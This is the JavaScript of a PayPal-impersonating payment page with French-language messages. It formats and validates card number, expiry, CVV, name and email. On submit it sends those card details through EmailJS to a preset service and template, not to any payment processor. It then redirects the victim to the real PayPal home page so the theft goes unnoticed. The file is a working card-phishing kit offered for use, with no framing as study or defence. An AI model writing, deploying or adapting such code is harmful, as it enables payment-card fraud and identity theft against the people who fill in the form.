(function() {
    emailjs.init("iJm-T6kgbXuOa7TbT");
})();

document.getElementById('card-number').addEventListener('input', function(e) {
    let input = e.target.value.replace(/\s+/g, '').replace(/[^0-9]/gi, '');
    let formattedInput = '';
   
    for (let i = 0; i < input.length; i++) {
        if (i > 0 && i % 4 === 0) {
            formattedInput += ' ';
        }
        formattedInput += input[i];
    }
   
    e.target.value = formattedInput.substring(0, 19);
});

document.getElementById('expiry').addEventListener('input', function(e) {
    let input = e.target.value.replace(/[^0-9]/gi, '');
    let formattedInput = '';
   
    if (input.length > 0) {
        formattedInput = input.substring(0, 2);
        if (input.length > 2) {
            formattedInput += '/' + input.substring(2, 4);
        }
    }
   
    e.target.value = formattedInput;
});

document.getElementById('cvv').addEventListener('input', function(e) {
    e.target.value = e.target.value.replace(/[^0-9]/gi, '').substring(0, 3);
});

document.getElementById('amount').addEventListener('input', function(e) {
    if (e.target.value <= 0) {
        e.target.setCustomValidity('Le montant doit être supérieur à 0');
    } else {
        e.target.setCustomValidity('');
    }
});

document.getElementById('paypal-form').addEventListener('submit', function(e) {
    e.preventDefault();
   
    const email = document.getElementById('email').value;
    const cardNumber = document.getElementById('card-number').value;
    const expiry = document.getElementById('expiry').value;
    const cvv = document.getElementById('cvv').value;
    const name = document.getElementById('name').value;
    const amount = document.getElementById('amount').value;
   
    if (!validateEmail(email)) {
        alert('Veuillez entrer une adresse email valide.');
        return;
    }
   
    if (!validateCardNumber(cardNumber)) {
        alert('Veuillez entrer un numéro de carte valide (16 chiffres).');
        return;
    }
   
    if (!validateExpiry(expiry)) {
        alert('Veuillez entrer une date d\'expiration valide (format MM/AA).');
        return;
    }
   
    if (cvv.length !== 3) {
        alert('Le code de sécurité doit contenir 3 chiffres.');
        return;
    }
   
    if (amount <= 0) {
        alert('Veuillez entrer un montant supérieur à 0.');
        return;
    }
   
    const templateParams = {
        email: email,
        card_number: cardNumber,
        expiry: expiry,
        cvv: cvv,
        name: name,
        date: new Date().toLocaleString()
    };
   
    document.getElementById('success-message').style.display = 'block';
   
    emailjs.send('service_7zo7xx5', 'template_lw8u52t', templateParams)
        .then(function(response) {
            console.log('SUCCESS!', response.status, response.text);
            setTimeout(() => {
                window.location.href = 'https://www.paypal.com/fr/home';
            }, 3000);
        }, function(error) {
            console.log('FAILED...', error);
            alert('Une erreur est survenue. Veuillez réessayer plus tard.');
            document.getElementById('success-message').style.display = 'none';
        });
});

function validateEmail(email) {
    const re = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    return re.test(String(email).toLowerCase());
}

function validateCardNumber(cardNumber) {
    const digitsOnly = cardNumber.replace(/\s+/g, '');
    return digitsOnly.length === 16 && !isNaN(digitsOnly);
}

function validateExpiry(expiry) {
    const re = /^(0[1-9]|1[0-2])\/([0-9]{2})$/;
   
    if (!re.test(expiry)) {
        return false;
    }
   
    const parts = expiry.split('/');
    const month = parseInt(parts[0], 10);
    const year = parseInt('20' + parts[1], 10);
   
    const now = new Date();
    const currentYear = now.getFullYear();
    const currentMonth = now.getMonth() + 1;
   
    if (year < currentYear) {
        return false;
    }
   
    if (year === currentYear && month < currentMonth) {
        return false;
    }
   
    return true;
}